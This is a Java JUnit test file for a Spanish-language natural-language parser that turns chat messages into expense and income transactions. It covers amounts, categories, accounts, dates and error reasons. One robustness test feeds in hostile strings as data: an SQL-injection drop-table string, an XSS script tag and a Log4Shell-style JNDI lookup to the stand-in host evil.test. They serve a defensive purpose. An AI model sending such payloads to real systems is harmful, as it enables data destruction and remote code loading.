package com.monei.nlp;

import static org.assertj.core.api.Assertions.assertThat;

import com.monei.accounts.AccountType;
import com.monei.categories.CategoryType;
import com.monei.categories.DefaultCategories;
import com.monei.transactions.TransactionType;
import java.time.Clock;
import java.time.Instant;
import java.time.LocalDate;
import java.util.ArrayList;
import java.util.List;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class MessageParserTest {

    // Miércoles 15 de abril de 2026 10:00 America/Bogota
    private static final Clock FIXED_CLOCK =
            Clock.fixed(Instant.parse("2026-04-15T15:00:00Z"), DateDetector.APP_ZONE);

    private final MessageParser parser = new MessageParser();

    private static ParserUserContext defaultUserContext() {
        List<AccountCandidate> accounts = List.of(
                new AccountCandidate(1L, "Efectivo", AccountType.CASH, true, false),
                new AccountCandidate(2L, "Nequi", AccountType.DIGITAL_WALLET, false, false),
                new AccountCandidate(3L, "Visa", AccountType.CARD, false, false),
                new AccountCandidate(4L, "Master", AccountType.CARD, false, false));

        List<CategoryCandidate> categories = new ArrayList<>();
        long id = 10L;
        for (DefaultCategories.Spec spec : DefaultCategories.INITIAL) {
            categories.add(new CategoryCandidate(id++, spec.name(), spec.type(), spec.isDefault()));
        }
        return new ParserUserContext(accounts, categories);
    }

    @ParameterizedTest(name = "no entendido sin excepción: [{0}]")
    @ValueSource(strings = {
        "",
        "   ",
        "🍔🚕💸",
        "???",
        "hola",
        "buenos dias",
        "almuerzo en el centro",
        "gasté 0",
        "gasté -15000",
        "3 de diciembre",
        "'; DROP TABLE transactions; --",
        "<script>alert('xss')</script>",
        "${jndi:ldap://evil.test/a}",
        "\u0000\u0007\u001B"
    })
    void entradasSinMontoOExtrañasDevuelvenNotUnderstoodSinLanzarExcepciones(String rawInput) {
        ParseResult result = parser.parse(rawInput, defaultUserContext(), FIXED_CLOCK);

        assertThat(result).isInstanceOf(ParseResult.NotUnderstood.class);
        ParseResult.NotUnderstood notUnderstood = (ParseResult.NotUnderstood) result;
        assertThat(notUnderstood.message()).isNotBlank();
        assertThat(notUnderstood.examples()).isNotEmpty();
    }

    @Test
    void entradaNulaYTextoLargoDevuelvenNotUnderstoodControlado() {
        ParseResult nullResult = parser.parse(null, defaultUserContext(), FIXED_CLOCK);
        assertThat(nullResult).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) nullResult).reason())
                .isEqualTo(NotUnderstoodReason.EMPTY_MESSAGE);

        String tooLong = "gasté 20000 en almuerzo " + "a".repeat(500);
        ParseResult longResult = parser.parse(tooLong, defaultUserContext(), FIXED_CLOCK);
        assertThat(longResult).isInstanceOf(ParseResult.NotUnderstood.class);
        ParseResult.NotUnderstood tooLongNotUnderstood = (ParseResult.NotUnderstood) longResult;
        assertThat(tooLongNotUnderstood.reason()).isEqualTo(NotUnderstoodReason.MESSAGE_TOO_LONG);
        assertThat(tooLongNotUnderstood.examples()).isNotEmpty();
    }

    @Test
    void soloNumeroValidoDevuelveParsedConTodosLosAvisosEstructurados() {
        ParseResult result = parser.parse("20000", defaultUserContext(), FIXED_CLOCK);

        assertThat(result).isInstanceOf(ParseResult.Parsed.class);
        ParseResult.Parsed parsed = (ParseResult.Parsed) result;
        assertThat(parsed.transaction().type()).isEqualTo(TransactionType.EXPENSE);
        assertThat(parsed.transaction().amount()).isEqualByComparingTo("20000");
        assertThat(parsed.transaction().category().name()).isEqualTo("Otros");
        assertThat(parsed.transaction().account().name()).isEqualTo("Efectivo");
        assertThat(parsed.transaction().occurredOn()).isEqualTo(LocalDate.of(2026, 4, 15));
        assertThat(parsed.warnings())
                .extracting(ParseWarning::code)
                .containsExactlyInAnyOrder(
                        ParseAssumptionCode.TYPE_ASSUMED_EXPENSE,
                        ParseAssumptionCode.CATEGORY_FALLBACK_OTHER,
                        ParseAssumptionCode.ACCOUNT_ASSUMED_DEFAULT,
                        ParseAssumptionCode.DATE_ASSUMED_TODAY);
    }

    @Test
    void mensajeCompletoDeGastoNoGeneraAvisos() {
        ParseResult result = parser.parse(
                "gasté 20.000 en almuerzo con nequi ayer", defaultUserContext(), FIXED_CLOCK);

        assertThat(result).isInstanceOf(ParseResult.Parsed.class);
        ParseResult.Parsed parsed = (ParseResult.Parsed) result;
        assertThat(parsed.transaction().type()).isEqualTo(TransactionType.EXPENSE);
        assertThat(parsed.transaction().amount()).isEqualByComparingTo("20000");
        assertThat(parsed.transaction().category().name()).isEqualTo("Comida");
        assertThat(parsed.transaction().account().name()).isEqualTo("Nequi");
        assertThat(parsed.transaction().occurredOn()).isEqualTo(LocalDate.of(2026, 4, 14));
        assertThat(parsed.warnings()).isEmpty();
    }

    @Test
    void mensajeCompletoDeIngresoNoGeneraAvisos() {
        ParseResult result = parser.parse(
                "recibí 1,5 millones de salario el 10/04 con nequi",
                defaultUserContext(),
                FIXED_CLOCK);

        assertThat(result).isInstanceOf(ParseResult.Parsed.class);
        ParseResult.Parsed parsed = (ParseResult.Parsed) result;
        assertThat(parsed.transaction().type()).isEqualTo(TransactionType.INCOME);
        assertThat(parsed.transaction().amount()).isEqualByComparingTo("1500000");
        assertThat(parsed.transaction().category().name()).isEqualTo("Salario");
        assertThat(parsed.transaction().account().name()).isEqualTo("Nequi");
        assertThat(parsed.transaction().occurredOn()).isEqualTo(LocalDate.of(2026, 4, 10));
        assertThat(parsed.warnings()).isEmpty();
    }

    @Test
    void fechaInvalidaOFuturaDevuelveNotUnderstoodConMensajeClaro() {
        ParseResult invalidDate = parser.parse(
                "gasté 20000 el 31 de febrero", defaultUserContext(), FIXED_CLOCK);
        assertThat(invalidDate).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) invalidDate).reason())
                .isEqualTo(NotUnderstoodReason.INVALID_DATE);

        ParseResult futureDate = parser.parse(
                "gasté 20000 el 03-12-2026", defaultUserContext(), FIXED_CLOCK);
        assertThat(futureDate).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) futureDate).reason())
                .isEqualTo(NotUnderstoodReason.FUTURE_DATE);
    }

    @Test
    void cuentaAmbiguaOInexistenteDevuelveNotUnderstoodConAyuda() {
        ParseResult ambiguous = parser.parse(
                "pagué 50000 en cine con tarjeta", defaultUserContext(), FIXED_CLOCK);
        assertThat(ambiguous).isInstanceOf(ParseResult.NotUnderstood.class);
        ParseResult.NotUnderstood ambiguousResult = (ParseResult.NotUnderstood) ambiguous;
        assertThat(ambiguousResult.reason()).isEqualTo(NotUnderstoodReason.ACCOUNT_AMBIGUOUS);
        assertThat(ambiguousResult.message()).contains("Visa").contains("Master");
        assertThat(ambiguousResult.examples())
                .anySatisfy(example -> assertThat(example).contains("Visa"))
                .anySatisfy(example -> assertThat(example).contains("Master"));

        ParseResult missingAccount = parser.parse(
                "pagué 20000 con daviplata", defaultUserContext(), FIXED_CLOCK);
        assertThat(missingAccount).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) missingAccount).reason())
                .isEqualTo(NotUnderstoodReason.ACCOUNT_NOT_FOUND);
    }

    @Test
    void limpiaCaracteresDeControlMezcladosConMontoValido() {
        ParseResult result = parser.parse(
                "gasté\u0000 15k\u0007 en taxi", defaultUserContext(), FIXED_CLOCK);

        assertThat(result).isInstanceOf(ParseResult.Parsed.class);
        ParseResult.Parsed parsed = (ParseResult.Parsed) result;
        assertThat(parsed.transaction().amount()).isEqualByComparingTo("15000");
        assertThat(parsed.transaction().category().name()).isEqualTo("Transporte");
        assertThat(parsed.transaction().note()).isEqualTo("gasté 15k en taxi");
    }

    @Test
    void contextoORelojNuloNoLanzaExcepcion() {
        ParseResult result = parser.parse("gasté 20000 en almuerzo", null, null);

        assertThat(result).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) result).reason())
                .isEqualTo(NotUnderstoodReason.MISSING_CATEGORY_FALLBACK);
    }

    @Test
    void aislaContextoEntreDosUsuarios() {
        ParserUserContext userAContext = new ParserUserContext(
                List.of(new AccountCandidate(11L, "Billetera A", AccountType.DIGITAL_WALLET, true, false)),
                List.of(
                        new CategoryCandidate(101L, "Mascotas", CategoryType.EXPENSE, false),
                        new CategoryCandidate(102L, "Otros", CategoryType.EXPENSE, true)));
        ParserUserContext userBContext = new ParserUserContext(
                List.of(new AccountCandidate(21L, "Efectivo", AccountType.CASH, true, false)),
                List.of(new CategoryCandidate(201L, "Otros", CategoryType.EXPENSE, true)));

        String message = "gasté 35000 en mascotas con billetera a";

        ParseResult resultA = parser.parse(message, userAContext, FIXED_CLOCK);
        ParseResult resultB = parser.parse(message, userBContext, FIXED_CLOCK);

        assertThat(resultA).isInstanceOf(ParseResult.Parsed.class);
        ParseResult.Parsed parsedA = (ParseResult.Parsed) resultA;
        assertThat(parsedA.transaction().account().name()).isEqualTo("Billetera A");
        assertThat(parsedA.transaction().category().name()).isEqualTo("Mascotas");

        assertThat(resultB).isInstanceOf(ParseResult.NotUnderstood.class);
        assertThat(((ParseResult.NotUnderstood) resultB).reason())
                .isEqualTo(NotUnderstoodReason.ACCOUNT_NOT_FOUND);
    }
}
